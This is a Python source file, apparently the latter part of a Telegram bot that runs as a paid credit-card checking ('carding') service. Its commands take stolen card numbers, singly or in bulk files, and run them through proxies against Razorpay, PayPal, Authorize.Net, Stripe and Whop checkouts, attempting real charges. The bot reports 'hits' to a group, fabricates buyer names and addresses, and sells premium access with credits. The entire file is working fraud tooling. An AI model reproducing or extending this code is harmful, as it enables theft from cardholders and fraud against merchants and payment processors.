            icon, label = "❌", "OFFLINE"
        lines.append(
            f"{icon} <b>API #{i}:</b> <code>{api}</code>\n"
            f"   ┣ Status: <b>{label}</b>\n"
            f"   ┣ Fails: <code>{st.get('consec_fails', 0)}</code> | OK: <code>{st.get('total_ok', 0)}</code>\n"
            f"   ┗ Latency: <code>{int(st.get('avg_ms', 0))}ms</code>"
        )
        btn_label = f"✅ Enable #{i}" if disabled else f"⛔ Disable #{i}"
        buttons.append([Button.inline(btn_label, f"shapi_toggle:{i}".encode())])
    buttons.append([Button.inline("🔄 Check & Refresh All", b"shapi_refresh")])
    return "\n".join(lines), buttons


@bot.on(events.NewMessage(pattern=r"^/api(?:@\w+)?$"))
async def cmd_shopify_apis(event):
    if not _is_any_admin(event.sender_id):
        return
    msg = await event.reply(premium_emoji("⏳ <b>Checking all Shopify API endpoints...</b>"), parse_mode="html")
    _sync_api_metrics()
    await asyncio.gather(*[check_shopify_api_health(u) for u in SHOPIFY_APIS], return_exceptions=True)
    text, buttons = await _build_shopify_api_panel()
    await msg.edit(premium_emoji(text), buttons=buttons, parse_mode="html")


@bot.on(events.CallbackQuery(pattern=rb"shapi_toggle:(\d+)"))
async def cb_shapi_toggle(event):
    if not is_admin(event.sender_id):
        await event.answer("❌ Admin only!", alert=True)
        return
    m = event.pattern_match
    if not m:
        return
    _sync_api_metrics()
    idx = int(m.group(1).decode()) - 1
    if idx < 0 or idx >= len(SHOPIFY_APIS):
        await event.answer("❌ Invalid API index!", alert=True)
        return
    api = SHOPIFY_APIS[idx]
    if api in _disabled_apis:
        _disabled_apis.discard(api)
        if api in _api_metrics:
            _api_metrics[api]["healthy"] = True
            _api_metrics[api]["consec_fails"] = 0
        await event.answer(f"✅ API #{idx+1} enabled!", alert=False)
    else:
        if len(SHOPIFY_APIS) - len(_disabled_apis) <= 1:
            await event.answer("⚠️ At least 1 active API required!", alert=True)
            return
        _disabled_apis.add(api)
        await event.answer(f"⛔ API #{idx+1} disabled!", alert=False)
    text, buttons = await _build_shopify_api_panel()
    try:
        await event.edit(premium_emoji(text), buttons=buttons, parse_mode="html")
    except Exception:
        pass


@bot.on(events.CallbackQuery(data=b"shapi_refresh"))
async def cb_shapi_refresh(event):
    if not is_admin(event.sender_id):
        await event.answer("❌ Admin only!", alert=True)
        return
    await event.answer("🔄 Testing endpoints...", alert=False)
    _sync_api_metrics()
    await asyncio.gather(*[check_shopify_api_health(u) for u in SHOPIFY_APIS], return_exceptions=True)
    text, buttons = await _build_shopify_api_panel()
    try:
        await event.edit(premium_emoji(text), buttons=buttons, parse_mode="html")
    except Exception:
        pass


@bot.on(events.NewMessage(pattern=r"^/addapi\s+(.+)$"))
async def cmd_add_shopify_api(event):
    if not _is_any_admin(event.sender_id):
        return

    m = event.pattern_match
    if not m:
        return

    url = m.group(1).strip().rstrip("/?")

    if not url.startswith(("http://", "https://")):
        url = f"https://{url}"

    if not url or "." not in url:
        await event.reply("❌ Invalid API URL.")
        return

    if url in SHOPIFY_APIS:
        await event.reply("⚠️ This API is already added.")
        return

    msg = await event.reply(premium_emoji(f"⏳ Testing API endpoint:\n<code>{url}</code>"), parse_mode="html")
    ok, ms, info = await check_shopify_api_health(url)
    if not ok:
        await msg.edit(premium_emoji(f"❌ <b>API Offline / Invalid</b>\n<code>{url}</code>\nReason: <code>{info}</code>"), parse_mode="html")
        return

    updated = list(SHOPIFY_APIS)
    updated.append(url)
    save_shopify_apis(updated)
    _sync_api_metrics()

    await msg.edit(
        premium_emoji(
            f"✅ <b>Shopify API Added!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <code>{url}</code>\n"
            f"⏱️ Latency: <code>{ms}ms</code>\n"
            f"📊 Total APIs: <code>{len(SHOPIFY_APIS)}</code>"
        ),
        parse_mode="html"
    )


@bot.on(events.NewMessage(pattern=r"^/rmapi\s+(.+)$"))
async def cmd_rm_shopify_api(event):
    if not _is_any_admin(event.sender_id):
        return

    m = event.pattern_match
    if not m:
        return

    target = m.group(1).strip()

    if not SHOPIFY_APIS:
        await event.reply("⚠️ No APIs available.")
        return

    if len(SHOPIFY_APIS) <= 1:
        await event.reply(
            premium_emoji("⚠️ Last API cannot be removed."),
            parse_mode="html"
        )
        return

    if target.isdigit():
        index = int(target) - 1

        if index < 0 or index >= len(SHOPIFY_APIS):
            await event.reply("❌ Invalid API number.")
            return

        removed_api = SHOPIFY_APIS[index]
        updated = list(SHOPIFY_APIS)
        updated.pop(index)

    else:
        removed_api = next(
            (api for api in SHOPIFY_APIS if api.rstrip("/") == target.rstrip("/")),
            None
        )

        if removed_api is None:
            await event.reply("❌ API not found.")
            return

        updated = [api for api in SHOPIFY_APIS if api != removed_api]

    save_shopify_apis(updated)
    _sync_api_metrics()

    await event.reply(
        premium_emoji(
            f"✅ API removed successfully!\n\n"
            f"🗑 Removed: <code>{removed_api}</code>\n"
            f"📊 Remaining APIs: <code>{len(SHOPIFY_APIS)}</code>"
        ),
        parse_mode="html"
    )


@bot.on(events.NewMessage(pattern=r"^/stats(?:@\w+)?$"))
async def admin_stats_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    _sync_api_metrics()
    api_lines = "\n".join(
        f"├─ {'⛔' if u in _disabled_apis else ('✅' if _api_metrics.get(u, {}).get('healthy') else '❌')} <code>{u}</code> ({int(_api_metrics.get(u, {}).get('avg_ms', 0))}ms)"
        for u in SHOPIFY_APIS
    )
    msg = (
        f"<b>╭──────────────────────────╮</b>\n"
        f"<b>│    📊 𝘽𝙊𝙏 𝙎𝙏𝘼𝙏𝙄𝙎𝙏𝙄𝘾𝙎    │</b>\n"
        f"<b>╰──────────────────────────╯</b>\n"
        f"<blockquote>"
        f"👥 <b>Users:</b> <code>{len(get_all_users())}</code>  |  💎 <b>Premium:</b> <code>{len(get_file_lines(PREMIUM_FILE))}</code>\n"
        f"🌐 <b>Sites:</b> <code>{len(load_sites())}</code>  |  🔌 <b>Proxies:</b> <code>{len(load_proxies())}</code>\n"
        f"🔑 <b>Keys:</b> <code>{len(get_file_lines(KEYS_FILE))}</code>  |  🚧 <b>Maint:</b> <code>{'ON' if is_maintenance() else 'OFF'}</code>"
        f"</blockquote>\n"
        f"<b>⚡ 𝗦𝗛𝗢𝗣𝗜𝗙𝗬 𝗔𝗣𝗜𝘀 ({len(SHOPIFY_APIS)})</b>\n{api_lines}"
    )
    await event.reply(premium_emoji(msg), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/Notice(?:\s|$)(.*)"))
async def notice_to_all_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    m = event.pattern_match
    notice_text = (m.group(1) if m and m.group(1) else "").strip()
    if not notice_text:
        await event.reply("⚠️ Notice message do! Example: /Notice Bot update aaya hai")
        return
    users = get_all_users()
    sent = 0
    for uid in users:
        try:
            await bot.send_message(uid, f"📢 NOTICE FROM ADMIN\n\n{notice_text}")
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            pass
    await event.reply(f"✅ Notice sent to {sent}/{len(users)} users.")


@bot.on(events.NewMessage(pattern=r"^/chkproxy\s+(\S+)"))
async def chk_proxy_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    m = event.pattern_match
    if not m:
        return
    px = m.group(1).strip()
    res = await test_proxy(px)
    await event.reply(premium_emoji(f"🔌 Proxy: <code>{px}</code> -> <b>{res.get('status', 'dead').upper()}</b> ({res.get('ms', 0)}ms)"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/clearproxy(?:@\w+)?$"))
async def clear_proxy_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
        await f.write("")
    await event.reply(premium_emoji("✅ Cleared all proxies."), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/getproxy(?:@\w+)?$"))
async def get_proxy_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    cur = load_proxies()
    await event.reply(premium_emoji(f"🔌 <b>Saved Proxies:</b> <code>{len(cur)}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/rzp(?:\s+([\s\S]+))?$"))
async def razorpay_single_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    ok_lim, _ = await enforce_user_check_limits(event, user_id, card_count=1, is_bulk=False)
    if not ok_lim:
        return
    m = event.pattern_match
    raw_arg = (m.group(1) if m and m.group(1) else "").strip()
    cards = extract_cc(raw_arg)
    url_m = re.search(r"(https?://\S+)", raw_arg)
    if not cards or not url_m:
        await event.reply(premium_emoji("❌ <b>Usage:</b> <code>/rzp https://pages.razorpay.com/pl_xxxx 4111111111111111|12|2028|123</code>"), parse_mode="html")
        return
    card = cards[0]
    rzp_url = url_m.group(1).strip()
    proxies = load_proxies()
    px = random.choice(proxies) if proxies else None
    msg = await event.reply(premium_emoji(f"⚡ <b>Checking Razorpay...</b>\n<code>{card}</code>"), parse_mode="html")
    t0 = time.monotonic()
    resp_txt = await _rzp_check_async(rzp_url, px, card)
    elapsed = time.monotonic() - t0
    update_daily_usage(user_id, 1)
    is_hit = "payment_id:" in resp_txt.lower() or "charged" in resp_txt.lower()
    st_label = "Charged" if is_hit else "Dead"
    res_obj = {"status": st_label, "message": resp_txt, "card": card, "gateway": "RAZORPAY", "price": "1.00 INR"}
    try:
        sender = await event.get_sender()
        fname = sender.first_name or "User"
    except Exception:
        fname = "User"
    formatted = await _format_hit_card(user_id, res_obj, st_label, fname, elapsed_sec=elapsed, mask_card=False)
    await msg.edit(premium_emoji(formatted), parse_mode="html")
    if is_hit:
        await send_realtime_hit_group(user_id, res_obj, st_label, fname, elapsed_sec=elapsed)


async def _run_single_custom_gate(event, gate_name: str, check_coro):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return
    if gate_name.lower() in _UPCOMING_GATE_NAMES:
        await event.reply(
            premium_emoji(
                f"🚀 <b>{gate_name.upper()} — UPCOMING</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"<i>Ye gateway abhi <b>UPCOMING</b> mein hai. Jaldi hi live hoga!</i>"
            ),
            parse_mode="html"
        )
        return
    ok_lim, _ = await enforce_user_check_limits(event, user_id, card_count=1, is_bulk=False)
    if not ok_lim:
        return
    raw_txt = (event.message.text or "").split(" ", 1)
    if len(raw_txt) < 2 or not raw_txt[1].strip():
        await event.reply(premium_emoji(f"⚠️ <b>Usage:</b> <code>/{gate_name.lower()} 4111111111111111|12|2028|123</code>"), parse_mode="html")
        return
    cards = extract_cc(raw_txt[1])
    if not cards:
        await event.reply(premium_emoji("❌ Invalid CC format. Use: <code>card|mm|yyyy|cvv</code>"), parse_mode="html")
        return
    card = cards[0]
    proxies = load_proxies()
    px = random.choice(proxies) if proxies else None
    msg = await event.reply(premium_emoji(f"⚡ <b>Checking {gate_name.upper()}...</b>\n<code>{card}</code>"), parse_mode="html")
    t0 = time.monotonic()
    res = await check_coro(card, px)
    elapsed = time.monotonic() - t0
    update_daily_usage(user_id, 1)
    try:
        sender = await event.get_sender()
        fname = sender.first_name or "User"
    except Exception:
        fname = "User"
    formatted = await _format_hit_card(user_id, res, res.get("status", "Dead"), fname, elapsed_sec=elapsed, mask_card=False)
    await msg.edit(premium_emoji(formatted), buttons=[[Button.inline("𝘾𝙊𝙋𝙔 𝘾𝘾", f"copycc_{card}".encode())]], parse_mode="html")
    if res.get("status") in ("Charged", "Approved"):
        await send_realtime_hit_group(user_id, res, res["status"], fname, elapsed_sec=elapsed)


async def _run_mass_custom_gate(event, gate_label: str, check_coro):
    user_id = event.sender_id
    chat_id = event.chat_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return
    if any(tag in gate_label.upper() for tag in ("PAYPAL", "AUTHORIZE.NET")):
        await event.reply(
            premium_emoji(
                f"🚀 <b>{gate_label} — UPCOMING</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"<i>Ye mass gateway abhi <b>UPCOMING</b> mein hai. Jaldi hi live hoga!</i>"
            ),
            parse_mode="html"
        )
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji(f"📄 Reply to a <code>.txt</code> file for <b>{gate_label} Mass</b>."), parse_mode="html")
        return
    rep = await event.get_reply_message()
    if not rep or not rep.file or not str(rep.file.name).endswith(".txt"):
        await event.reply(premium_emoji("❌ Sirf <code>.txt</code> file reply karo."), parse_mode="html")
        return

    fpath = await rep.download_media()
    try:
        async with aiofiles.open(fpath, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
    finally:
        try:
            os.remove(fpath)
        except Exception:
            pass

    cards = extract_cc(content)
    if not cards:
        await event.reply(premium_emoji("❌ File mein koi valid CC nahi mila."), parse_mode="html")
        return

    if not await _enforce_concurrent_and_free_line_cap(event, user_id, content, len(cards)):
        return

    limits = get_user_tier_limits(user_id)
    if len(cards) > limits["file_cap"]:
        cards = cards[:limits["file_cap"]]

    ok_lim, _ = await enforce_user_check_limits(event, user_id, card_count=len(cards), is_bulk=True)
    if not ok_lim:
        return

    USER_ACTIVE_BULK[user_id] = True
    try:
        sender = await event.get_sender()
        username = sender.first_name or f"user_{user_id}"
    except Exception:
        username = f"user_{user_id}"

    proxies = load_proxies()
    status_msg = await event.reply(premium_emoji(f"⚡ <b>{gate_label} MASS</b> — Checking <code>{len(cards)}</code> cards..."), parse_mode="html")
    total_cards = len(cards)
    session_key = f"cg_{user_id}_{status_msg.id}"
    all_results = {"charged": [], "approved": [], "dead": [], "error_cards": [], "errors": 0, "total": total_cards, "checked": 0, "start_time": time.time()}
    stop_event = asyncio.Event()
    workers = []
    active_sessions[session_key] = {
        "paused": False, "stopped": False, "stop_event": stop_event, "workers": workers,
        "owner_id": user_id, "chat_id": chat_id, "message_id": status_msg.id, "username": username, "results": all_results
    }

    queue = asyncio.Queue()
    for c in cards:
        await queue.put(c)

    last_ui = [time.time()]
    ui_lock = asyncio.Lock()

    async def worker():
        while not stop_event.is_set() and session_key in active_sessions:
            st = active_sessions.get(session_key)
            if not st or st.get("stopped"):
                break
            if st.get("paused") is True or is_global_paused():
                await asyncio.sleep(0.3)
                continue
            try:
                card = queue.get_nowait()
            except asyncio.QueueEmpty:
                break
            px = random.choice(proxies) if proxies else None
            t0 = time.monotonic()
            res = await check_coro(card, px)
            el = time.monotonic() - t0
            all_results["checked"] += 1
            update_daily_usage(user_id, 1)
            if res.get("status") == "Charged":
                all_results["charged"].append(res)
                await send_realtime_hit_group(user_id, res, "Charged", username, elapsed_sec=el)
            elif res.get("status") == "Approved":
                all_results["approved"].append(res)
                await send_realtime_hit_group(user_id, res, "Approved", username, elapsed_sec=el)
            else:
                all_results["dead"].append(res)
            queue.task_done()
            if (time.time() - last_ui[0] >= 2.0 or all_results["checked"] == total_cards) and not ui_lock.locked():
                async with ui_lock:
                    last_ui[0] = time.time()
                    await update_progress(chat_id, status_msg.id, all_results, all_results["checked"], username, session_key=session_key)

    workers.extend([asyncio.create_task(worker()) for _ in range(min(limits["workers"], total_cards))])
    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        USER_ACTIVE_BULK.pop(user_id, None)
        active_sessions.pop(session_key, None)
        try:
            await status_msg.delete()
        except Exception:
            pass
        await send_final_results(chat_id, all_results)


@bot.on(events.NewMessage(pattern=r"^/pp(?:@\w+)?(?:\s|$)"))
async def paypal_single_cmd(event):
    await _run_single_custom_gate(event, "pp", check_paypal_charge_card)


@bot.on(events.NewMessage(pattern=r"^/mpp(?:@\w+)?(?:\s|$)"))
async def paypal_mass_cmd(event):
    await _run_mass_custom_gate(event, "PAYPAL $1.00", check_paypal_charge_card)


@bot.on(events.NewMessage(pattern=r"^/au(?:@\w+)?(?:\s|$)"))
async def authorizenet_single_cmd(event):
    await _run_single_custom_gate(event, "au", check_authorizenet_card)


@bot.on(events.NewMessage(pattern=r"^/mau(?:@\w+)?(?:\s|$)"))
async def authorizenet_mass_cmd(event):
    await _run_mass_custom_gate(event, "AUTHORIZE.NET $1.00", check_authorizenet_card)


@bot.on(events.NewMessage(pattern=r"^/sa(?:@\w+)?(?:\s|$)"))
async def stripe_auth_single_cmd(event):
    await _run_single_custom_gate(event, "sa", check_stripe_auth_card)


@bot.on(events.NewMessage(pattern=r"^/msa(?:@\w+)?(?:\s|$)"))
async def stripe_auth_mass_cmd(event):
    await _run_mass_custom_gate(event, "STRIPE AUTH", check_stripe_auth_card)


@bot.on(events.NewMessage(pattern=r"^/mrzp(?:\s+(https?://\S+))?$"))
async def razorpay_mass_cmd(event):
    m = event.pattern_match
    url_arg = (m.group(1) if m and m.group(1) else "").strip()
    if not url_arg:
        await event.reply(premium_emoji("⚠️ <b>Usage:</b> Reply to <code>.txt</code> file with <code>/mrzp https://pages.razorpay.com/pl_xxxx</code>"), parse_mode="html")
        return

    async def _rzp_wrapper(card, px):
        txt = await _rzp_check_async(url_arg, px, card)
        is_hit = "payment_id:" in txt.lower() or "charged" in txt.lower()
        return {"status": "Charged" if is_hit else "Dead", "message": txt, "card": card, "gateway": "RAZORPAY", "price": "1.00 INR"}

    await _run_mass_custom_gate(event, "RAZORPAY", _rzp_wrapper)


@bot.on(events.NewMessage(pattern=r"^/st(?:@\w+)?(?:\s|$)"))
async def stripe_hitter_cmd(event):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return
    if not (is_admin(user_id) or is_premium(user_id)):
        await event.reply(premium_emoji("❌ <b>/st Stripe Hitter sirf Premium / Admin / Owner ke liye hai.</b>"), parse_mode="html")
        return
    parts = (event.message.text or "").split()
    url = parts[1].strip() if (len(parts) >= 2 and parts[1].startswith("http")) else None
    raw_cc = " ".join(parts[2:] if url else parts[1:])
    if not url:
        await event.reply(premium_emoji("⚠️ <b>Usage:</b> <code>/st https://checkout.stripe.com/... 4111111111111111|12|2028|123</code>"), parse_mode="html")
        return
    lim = get_user_tier_limits(user_id)
    cards = extract_cc(raw_cc)[: lim["hitter_cap"]]
    if not cards:
        await event.reply(premium_emoji("❌ <b>Koi valid card nahi mila.</b>"), parse_mode="html")
        return
    px_url = _hitter_proxy_url()
    status_msg = await event.reply(premium_emoji(f"⚡ <b>STRIPE HITTER</b> — Checking <code>{len(cards)}</code> card(s)..."), parse_mode="html")
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=40)) as session:
        pk, cs, amount = await stripe_extract_from_api(session, url, px_url)
        if not (pk and cs):
            pk2, cs2, amt2 = await stripe_manual_extract(session, url, px_url)
            pk, cs, amount = pk or pk2, cs or cs2, amount or amt2
        if not (pk and cs):
            await status_msg.edit(premium_emoji("❌ <b>Stripe checkout session (pk/cs) extract nahi ho saka.</b>"), parse_mode="html")
            return
        amount = amount or "100"
        amount_usd = int(amount) / 100 if str(amount).isdigit() else 0.0
        cg = ap = dc = 0
        out_lines = []
        for card in cards:
            res = await stripe_check_card(session, card, pk, cs, amount, _hitter_proxy_url() or px_url)
            update_daily_usage(user_id, 1)
            st_val, msg_val = res.get("status", "Declined"), res.get("message", "Declined")
            if st_val == "Charged":
                cg += 1
                out_lines.append(f"💎 <b>CHARGED</b> (<code>${amount_usd:.2f}</code>): <code>{card}</code> — <code>{msg_val}</code>")
            elif st_val == "Approved":
                ap += 1
                out_lines.append(f"✅ <b>APPROVED</b> (<code>${amount_usd:.2f}</code>): <code>{card}</code> — <code>{msg_val}</code>")
            else:
                dc += 1
                out_lines.append(f"❌ <b>DECLINED</b>: <code>{card}</code> — <code>{msg_val}</code>")
        await status_msg.edit(
            premium_emoji(
                f"💳 <b>STRIPE HITTER DONE</b>\n"
                f"💰 <b>Amount:</b> <code>${amount_usd:.2f}</code> | 💎 <code>{cg}</code> | ✅ <code>{ap}</code> | ❌ <code>{dc}</code>\n"
                + "\n".join(out_lines[:20])
            ),
            parse_mode="html",
        )


@bot.on(events.NewMessage(pattern=r"^/hit(?:@\w+)?(?:\s|$)"))
async def whop_hitter_cmd(event):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return
    if not (is_admin(user_id) or is_premium(user_id)):
        await event.reply(premium_emoji("❌ <b>/hit Whop Hitter sirf Premium / Admin / Owner ke liye hai.</b>"), parse_mode="html")
        return
    parts = (event.message.text or "").split()[1:]
    url = parts[0] if (parts and parts[0].startswith("http")) else ""
    raw_text = " ".join(parts[1:] if url else parts)
    if not url:
        await event.reply(premium_emoji("⚠️ <b>Usage:</b> <code>/hit https://whop.com/checkout/... 4111111111111111|12|2028|123</code>"), parse_mode="html")
        return
    lim = get_user_tier_limits(user_id)
    cards = extract_cc(raw_text)[: lim["hitter_cap"]]
    if not cards:
        await event.reply(premium_emoji("❌ <b>Koi valid card nahi mila.</b>"), parse_mode="html")
        return
    status_msg = await event.reply(premium_emoji(f"⚡ <b>WHOP HITTER</b> — Checking <code>{len(cards)}</code> card(s)..."), parse_mode="html")
    paid = 0
    lines = []
    for card in cards:
        n, mm, yy, cvv = card.split("|")
        st = random.choice(list(_STATE_ZIPS.keys()))
        cc_obj = {
            "number": n, "month": mm, "year": yy, "cvv": cvv,
            "email": f"buyer{random.randint(100,99999)}@gmail.com",
            "name": f"{random.choice(_RZP_FNAMES)} {random.choice(_RZP_LNAMES)}",
            "line1": f"{random.randint(100,9999)} {random.choice(_RZP_STREETS)}",
            "city": _STATE_CITY[st], "state": st, "postal": _STATE_ZIPS[st],
        }
        res = await process_whop_checkout(url, cc_obj, _hitter_proxy_url())
        update_daily_usage(user_id, 1)
        if res.get("success"):
            paid += 1
            lines.append(f"💎 <b>WHOP PAID</b> (<code>{res.get('amount', 0):.2f} {res.get('currency', 'USD')}</code>): <code>{card}</code>")
        else:
            lines.append(f"❌ <b>FAILED</b>: <code>{card}</code> — <code>{res.get('message', 'Declined')}</code>")
    await status_msg.edit(
        premium_emoji(f"⚡ <b>WHOP HITTER DONE</b> — 💎 Paid: <code>{paid}</code> | ❌ Failed: <code>{len(cards)-paid}</code>\n" + "\n".join(lines[:20])),
        parse_mode="html",
    )


def _build_start_buttons():
    targets = sync_channel_runtime()
    extra_rows = []
    for i in range(0, len(targets), 2):
        pair = targets[i:i + 2]
        extra_rows.append([Button.url(t["label"], t.get("url") or MAIN_CHANNEL_URL) for t in pair])
    return [
        [
            Button.inline("𝘾𝙃𝙀𝘾𝙆𝙀𝙍 🔍", b"checker"),
            Button.inline("𝘽𝙐𝙔 𝙉𝙊𝙒 🦄", b"buy"),
        ],
        [
            Button.inline("𝙏𝙊𝙊𝙇𝙎 🛠️", b"tools_menu"),
            Button.inline("𝙎𝙐𝙋𝙋𝙊𝙍𝙏 🆘", b"support_menu"),
        ],
        *extra_rows,
    ]


@bot.on(events.NewMessage(pattern=r"^/start(?:@\w+)?$"))
async def start(event):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return
    try:
        sender = await event.get_sender()
        first_name = sender.first_name or "Unknown"
    except Exception:
        first_name = "Unknown"

    if is_admin(user_id):
        plan, joined, plan_emoji = "👑 Admin", "∞ Lifetime", "👑"
    elif is_premium(user_id):
        plan, joined, plan_emoji = "💎 Premium", "Active", "💎"
    else:
        plan, joined, plan_emoji = "⭐ Free", "Trial", "⭐"

    welcome_msg = (
        f"<b>╭──────────────────────────╮</b>\n"
        f"<b>│  ⚡ 𝘼𝙐𝙏𝙊 𝙎𝙃𝙊𝙋𝙄𝙁𝙔 𝘽𝙊𝙏 ⚡  │</b>\n"
        f"<b>╰──────────────────────────╯</b>\n"
        f"<blockquote>\n"
        f"<b>👤 𝗨𝘀𝗲𝗿    :</b> <a href=\"tg://user?id={user_id}\">{first_name}</a>\n"
        f"<b>🆔 𝗨𝘀𝗲𝗿 𝗜𝗗 :</b> <code>{user_id}</code>\n"
        f"<b>{plan_emoji} 𝗔𝗰𝗰𝗲𝘀𝘀  :</b> <b>{plan}</b>\n"
        f"<b>📅 𝗦𝘁𝗮𝘁𝘂𝘀  :</b> <code>{joined}</code>\n"
        f"<b>💰 𝗖𝗿𝗲𝗱𝗶𝘁𝘀 :</b> <code>{'∞' if is_admin(user_id) else get_user_credits(user_id)}</code>\n"
        f"</blockquote>\n"
        f"<b>👑 𝗗𝗲𝘃     :</b> <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a>\n"
        f"<b>🎁 𝗙𝗿𝗲𝗲 𝗖𝗹𝗮𝗶𝗺:</b> <code>/claim</code> (<code>+1500</code> every 8h)"
    )

    await bot.send_file(
        event.chat_id,
        file=PHOTO_URL,
        caption=premium_emoji(welcome_msg),
        buttons=_build_start_buttons(),
        parse_mode="html",
        force_document=False
    )


@bot.on(events.CallbackQuery(data=b"back_to_start"))
async def back_to_start_cb(event):
    await event.edit(
        premium_emoji("<b>⚡ Main Menu — Send <code>/start</code> or choose an option:</b>"),
        buttons=_build_start_buttons(),
        parse_mode="html"
    )


@bot.on(events.CallbackQuery(data=b"checker"))
async def checker_cb(event):
    await event.edit(
        premium_emoji(
            "<b>⚡ GATEWAYS</b>\n"
            "• <code>/cc</code> / <code>/chk</code> — Auto Shopify\n"
            "• <code>/rzp</code> / <code>/mrzp</code> — Razorpay\n"
            "• <code>/pp</code> / <code>/mpp</code> — PayPal $1.00\n"
            "• <code>/au</code> / <code>/mau</code> — Authorize.Net $1.00\n"
            "• <code>/sa</code> / <code>/msa</code> — Stripe Auth\n"
            "• <code>/st</code> / <code>/hit</code> — Stripe & Whop Hitters"
        ),
        buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start")]],
        parse_mode="html"
    )


@bot.on(events.CallbackQuery(data=b"tools_menu"))
async def tools_cb(event):
    await event.edit(
        premium_emoji(
            "<b>🛠️ TOOLS & CREDITS</b>\n"
            "• <code>/claim</code> — Claim 1,500 credits every 8 hours\n"
            "• <code>/credits</code> — View balance & tier limits\n"
            "• <code>/plan</code> — Tier + credits panel\n"
            "• <code>/scrape</code> · <code>/split</code> · <code>/merge</code> · <code>/clean</code> — CC file tools\n"
            "• <code>/bin</code> · <code>/ip</code> · <code>/iban</code> · <code>/fake</code> — Lookups"
        ),
        buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start")]],
        parse_mode="html"
    )


@bot.on(events.CallbackQuery(data=b"buy"))
async def buy_cb(event):
    await event.edit(
        premium_emoji(
            "<b>🦄 BUY PREMIUM</b>\n"
            "Contact owner for premium keys."
        ),
        buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start")]],
        parse_mode="html"
    )


@bot.on(events.CallbackQuery(data=b"support_menu"))
async def support_cb(event):
    await event.edit(
        premium_emoji(
            "<b>🆘 SUPPORT</b>\n"
            "Use <code>/fb</code> to send feedback to the owner."
        ),
        buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start")]],
        parse_mode="html"
    )


# ============================================================
# RUNNER
# ============================================================
def _ensure_event_loop():
    try:
        loop = asyncio.get_event_loop()
        if loop.is_closed():
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
        return loop
    except RuntimeError:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        return loop


def run_bot():
    init_db()
    sync_channel_runtime()
    loop = _ensure_event_loop()
    print(f"🔥 BOT RUNNER V2 ENGAGED (REPLICA={REPLICA_ID}) 🔥", flush=True)

    while True:
        try:
            if not bot.is_connected():
                bot.start(bot_token=BOT_TOKEN)
            else:
                if not bot.loop.is_running():
                    bot.loop.run_until_complete(bot.connect())
                    if not bot.loop.run_until_complete(bot.is_user_authorized()):
                        bot.start(bot_token=BOT_TOKEN)

            if FAKE_HITS_ENABLED:
                bot.loop.create_task(start_fake_hits())

            print("✅ Bot connected & listening for updates...", flush=True)
            bot.run_until_disconnected()
            break
        except KeyboardInterrupt:
            print("🛑 Bot stopped manually.", flush=True)
            break
        except FloodWaitError as fw:
            wait_sec = max(1, int(getattr(fw, "seconds", 30))) + 2
            print(f"⏳ FloodWaitError: waiting {wait_sec}s...", flush=True)
            time.sleep(wait_sec)
        except Exception as exc:
            err_msg = str(exc)
            print(f"💥 Bot error: {err_msg}", flush=True)

            m_wait = re.search(r"A wait of (\d+) seconds is required", err_msg)
            if m_wait:
                wait_sec = max(1, int(m_wait.group(1))) + 2
                print(f"⏳ Rate limit wait: sleeping {wait_sec}s...", flush=True)
                time.sleep(wait_sec)
                continue

            if "not registered in the system" in err_msg.lower() or "authorization key" in err_msg.lower():
                print("⚠️ Auth key reset — reconnecting fresh...", flush=True)
                try:
                    if bot.is_connected():
                        bot.disconnect()
                except Exception:
                    pass
                time.sleep(5)
                continue

            time.sleep(5)


if __name__ == "__main__":
    run_bot()
